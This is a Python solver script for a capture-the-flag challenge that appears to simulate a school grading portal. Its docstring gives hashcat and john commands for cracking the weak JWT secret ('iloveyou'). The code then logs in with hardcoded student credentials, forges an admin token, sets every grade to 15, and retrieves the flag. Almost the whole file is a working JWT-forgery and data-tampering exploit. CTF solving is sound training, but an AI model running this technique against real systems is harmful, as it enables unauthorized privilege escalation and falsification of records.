#!/usr/bin/env python3
"""
Naj7ni — solver

1. Login as the student to get a JWT
2. Crack the HS256 secret — "iloveyou" (index 4 in rockyou.txt)
   hashcat -m 16500 jwt.txt rockyou.txt
   john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256
3. Forge an admin JWT (change role to admin)
4. Update grades to make the student pass (average >= 10/20)
5. Discover /api/transcript — flag is in the validation_code field
"""

import sys
import jwt
import requests

URL = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://localhost:8080'

s = requests.Session()

r = s.post(f'{URL}/api/login', json={'username': 'rayan.mejri', 'password': 'banga132'})
assert r.status_code == 200, f'Login failed: {r.text}'
student_token = r.json()['token']

secret = 'iloveyou'

payload = jwt.decode(student_token, secret, algorithms=['HS256'])
payload['role'] = 'admin'
admin_token = jwt.encode(payload, secret, algorithm='HS256')

headers = {'Authorization': f'Bearer {admin_token}'}

r = s.get(f'{URL}/api/grades', headers=headers)
assert r.status_code == 200, f'Failed to get grades: {r.text}'
grades = r.json()['grades']

for g in grades:
    s.put(f'{URL}/api/grades/{g["id"]}', json={'grade': 15}, headers=headers)

r = s.get(f'{URL}/api/transcript', headers=headers)
assert r.status_code == 200, f'Failed to get transcript: {r.text}'
data = r.json()
assert 'validation_code' in data, f'No flag — student result: {data.get("result")}'
print(f'FLAG: {data["validation_code"]}')
